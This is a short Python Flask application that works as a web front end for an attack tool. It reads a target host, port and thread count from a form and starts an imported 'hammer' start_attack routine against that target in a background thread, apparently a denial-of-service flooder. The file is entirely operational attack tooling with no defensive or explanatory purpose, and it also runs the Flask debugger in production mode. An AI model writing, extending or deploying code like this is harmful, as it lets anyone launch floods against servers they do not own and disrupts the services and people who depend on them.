
from flask import Flask, render_template, request
import threading
from hammer import start_attack

app = Flask(__name__)

@app.route('/', methods=['GET', 'POST'])
def index():
    if request.method == 'POST':
        host = request.form['host']
        port = int(request.form['port'])
        turbo = int(request.form['turbo'])
        threading.Thread(target=start_attack, args=(host, port, turbo), daemon=True).start()
        return f"Attack started on {host}:{port} with {turbo} threads!"
    return render_template('index.html')

if __name__ == '__main__':
    app.run(debug=True)
